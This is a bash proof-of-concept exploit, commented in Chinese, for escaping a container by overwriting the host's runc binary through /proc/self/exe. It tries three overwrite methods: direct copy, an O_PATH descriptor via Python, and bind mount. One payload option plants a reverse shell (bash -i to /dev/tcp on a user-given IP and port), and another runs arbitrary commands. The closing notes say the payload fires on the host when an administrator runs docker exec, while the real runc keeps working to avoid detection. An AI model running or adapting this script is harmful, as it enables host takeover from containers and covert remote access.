#!/bin/bash
# =============================================================================
# PoC: /proc/self/exe 覆盖逃逸
# 场景: 利用 /proc/self/exe 指向宿主机 runc 二进制的特性
# 原理: 容器内 /proc/self/exe 指向宿主机的 runc 二进制文件
#       通过覆盖该文件，在管理员执行 docker exec 时执行恶意代码
# 前提: 需要容器内 root + 写权限到容器文件系统
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./proc-self-exe.sh [payload_type: reverse|proof|custom]

set -euo pipefail

PAYLOAD_TYPE="${1:-proof}"  # proof=仅证明, reverse=反弹shell, custom=自定义
PROOF_FILE="/tmp/proc-self-exe-proof"
CLEANUP_DONE=0

# ==================== 颜色输出 ====================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    log_info "清理完成"
}
trap cleanup EXIT INT TERM

# ==================== 检查前置条件 ====================
check_prerequisites() {
    log_info "检查前置条件..."

    if [[ "$(id -u)" -ne 0 ]]; then
        log_error "需要容器内 root 权限"
        exit 1
    fi

    # 确认在容器内
    if [[ -f /.dockerenv ]] || [[ -f /run/.containerenv ]]; then
        log_ok "检测到容器环境"
    fi

    # 检查 /proc/self/exe
    local exe_target
    exe_target=$(readlink /proc/self/exe 2>/dev/null || echo "")
    if [[ -z "$exe_target" ]]; then
        log_error "无法读取 /proc/self/exe"
        exit 1
    fi
    log_ok "/proc/self/exe -> $exe_target"

    # 检查容器文件系统是否可写
    if [[ -w / ]]; then
        log_ok "容器根目录可写"
    else
        log_warn "容器根目录可能不可写"
    fi
}

# ==================== 生成不同类型的 Payload ====================
generate_payload() {
    local payload_content=""
    local payload_path="/tmp/.proc_exe_payload_$$"

    case "$PAYLOAD_TYPE" in
        "proof")
            # 证明型 Payload: 在宿主机上创建证明文件
            payload_content='#!/bin/bash
# /proc/self/exe 覆盖证明
echo "[*] CVE: /proc/self/exe overwrite"
echo "[*] 执行时间: $(date)" > /tmp/proc-self-exe-proof
echo "[*] 执行用户: $(id)" >> /tmp/proc-self-exe-proof
echo "[*] 主机名: $(hostname)" >> /tmp/proc-self-exe-proof
exec /usr/bin/runc "$@"  # 调用原始 runc 保持正常功能
'
            ;;
        "reverse")
            # 反弹 Shell Payload
            read -rp "请输入反弹地址 (IP:端口): " reverse_addr
            local rhost="${reverse_addr%:*}"
            local rport="${reverse_addr#*:}"
            payload_content="#!/bin/bash
# 反弹 Shell Payload
bash -i >& /dev/tcp/$rhost/$rport 0>&1 &
exec /usr/bin/runc \"\$@\"
"
            ;;
        "custom")
            # 自定义命令
            read -rp "请输入要执行的命令: " custom_cmd
            payload_content="#!/bin/bash
# 自定义 Payload
$custom_cmd &
exec /usr/bin/runc \"\$@\"
"
            ;;
        *)
            log_error "未知 payload 类型: $PAYLOAD_TYPE"
            exit 1
            ;;
    esac

    echo "$payload_content" > "$payload_path"
    chmod +x "$payload_path"
    echo "$payload_path"
}

# ==================== 查找 runc 路径 ====================
find_runc_path() {
    log_info "查找宿主机 runc 路径..."

    local runc_target
    runc_target=$(readlink /proc/self/exe 2>/dev/null || echo "")

    if [[ -n "$runc_target" ]]; then
        log_ok "runc 路径: $runc_target"
        echo "$runc_target"
        return 0
    fi

    # 尝试常见路径
    for path in /usr/bin/runc /usr/sbin/runc /usr/local/bin/runc /usr/local/sbin/runc; do
        log_info "尝试: $path"
        echo "$path"
        return 0
    done

    log_error "无法确定 runc 路径"
    return 1
}

# ==================== 方法1: 直接覆盖 /proc/self/exe ====================
method_direct_overwrite() {
    log_info "方法1: 直接覆盖 /proc/self/exe"

    local payload_path="$1"

    # 尝试直接写入
    if cp "$payload_path" /proc/self/exe 2>/dev/null; then
        log_ok "/proc/self/exe 直接覆盖成功"
        return 0
    fi

    log_warn "直接覆盖失败，尝试其他方式..."

    # 通过 /proc/self/fd
    local exe_fd
    exe_fd=$(ls -la /proc/self/fd/ 2>/dev/null | grep "exe" | awk '{print $9}' | head -n1)
    if [[ -n "$exe_fd" ]]; then
        if cp "$payload_path" "/proc/self/fd/$exe_fd" 2>/dev/null; then
            log_ok "通过 FD 覆盖成功"
            return 0
        fi
    fi

    return 1
}

# ==================== 方法2: 利用 O_PATH 文件描述符 ====================
method_opath_fd() {
    log_info "方法2: 利用 O_PATH + /proc/self/fd"

    local payload_path="$1"

    # 使用 Python 打开 O_PATH fd
    if command -v python3 &>/dev/null; then
        python3 << PYEOF
import os
import shutil

# 打开 /proc/self/exe 的 O_PATH fd
fd = os.open("/proc/self/exe", os.O_PATH)
fd_path = f"/proc/self/fd/{fd}"
print(f"[*] 获取 FD: {fd} -> {fd_path}")

# 读取当前链接目标
target = os.readlink(fd_path)
print(f"[*] 目标: {target}")

try:
    # 使用 fd 路径覆盖
    shutil.copy2("$payload_path", fd_path)
    print("[+] 覆盖成功!")
except Exception as e:
    print(f"[-] 覆盖失败: {e}")
    try:
        # 备选: 用 os.open + os.write
        wfd = os.open(fd_path, os.O_WRONLY)
        with open("$payload_path", "rb") as f:
            os.write(wfd, f.read())
        os.close(wfd)
        print("[+] 通过 write 覆盖成功!")
    except Exception as e2:
        print(f"[-] write 也失败: {e2}")

os.close(fd)
PYEOF
        return $?
    fi

    return 1
}

# ==================== 方法3: bind mount 替换 ====================
method_bind_mount() {
    log_info "方法3: bind mount 替换 runc"

    local payload_path="$1"

    # 找到容器内 runc 对应的路径
    local runc_host_path
    runc_host_path=$(readlink /proc/self/exe 2>/dev/null || echo "")

    if [[ -z "$runc_host_path" ]]; then
        log_error "无法确定 runc 路径"
        return 1
    fi

    # 尝试 bind mount
    if mount --bind "$payload_path" /proc/self/exe 2>/dev/null; then
        log_ok "Bind mount 成功"
        return 0
    fi

    log_warn "Bind mount 失败"
    return 1
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " /proc/self/exe 覆盖逃逸 PoC"
    echo "============================================="
    echo ""
    log_info "Payload 类型: $PAYLOAD_TYPE"
    echo ""

    check_prerequisites

    # 生成 Payload
    local payload_path
    payload_path=$(generate_payload)
    log_ok "Payload 已生成: $payload_path"
    log_info "Payload 内容:"
    cat "$payload_path"
    echo ""

    # 尝试各种覆盖方法
    if method_direct_overwrite "$payload_path"; then
        log_ok "逃逸 payload 已植入 (直接覆盖)"
    elif method_opath_fd "$payload_path"; then
        log_ok "逃逸 payload 已植入 (O_PATH FD)"
    elif method_bind_mount "$payload_path"; then
        log_ok "逃逸 payload 已植入 (bind mount)"
    else
        log_warn "所有覆盖方法均失败"
        log_info "可能原因:"
        log_info "  1. 容器非特权模式且安全配置限制了写入"
        log_info "  2. 需要 AppArmor/seccomp 配置允许"
        log_info "  3. runc 版本已修补"
    fi

    # 清理 payload
    rm -f "$payload_path" 2>/dev/null || true

    echo ""
    log_info "PoC 执行完毕"
    log_info ""
    log_info "利用说明:"
    log_info "  1. Payload 被植入后等待管理员 docker exec"
    log_info "  2. 管理员执行 docker exec 时触发覆盖的 runc"
    log_info "  3. 恶意代码在宿主机上执行"
    log_info "  4. 同时保持原始 runc 功能不被发现 (exec runc)"
}

main "$@"
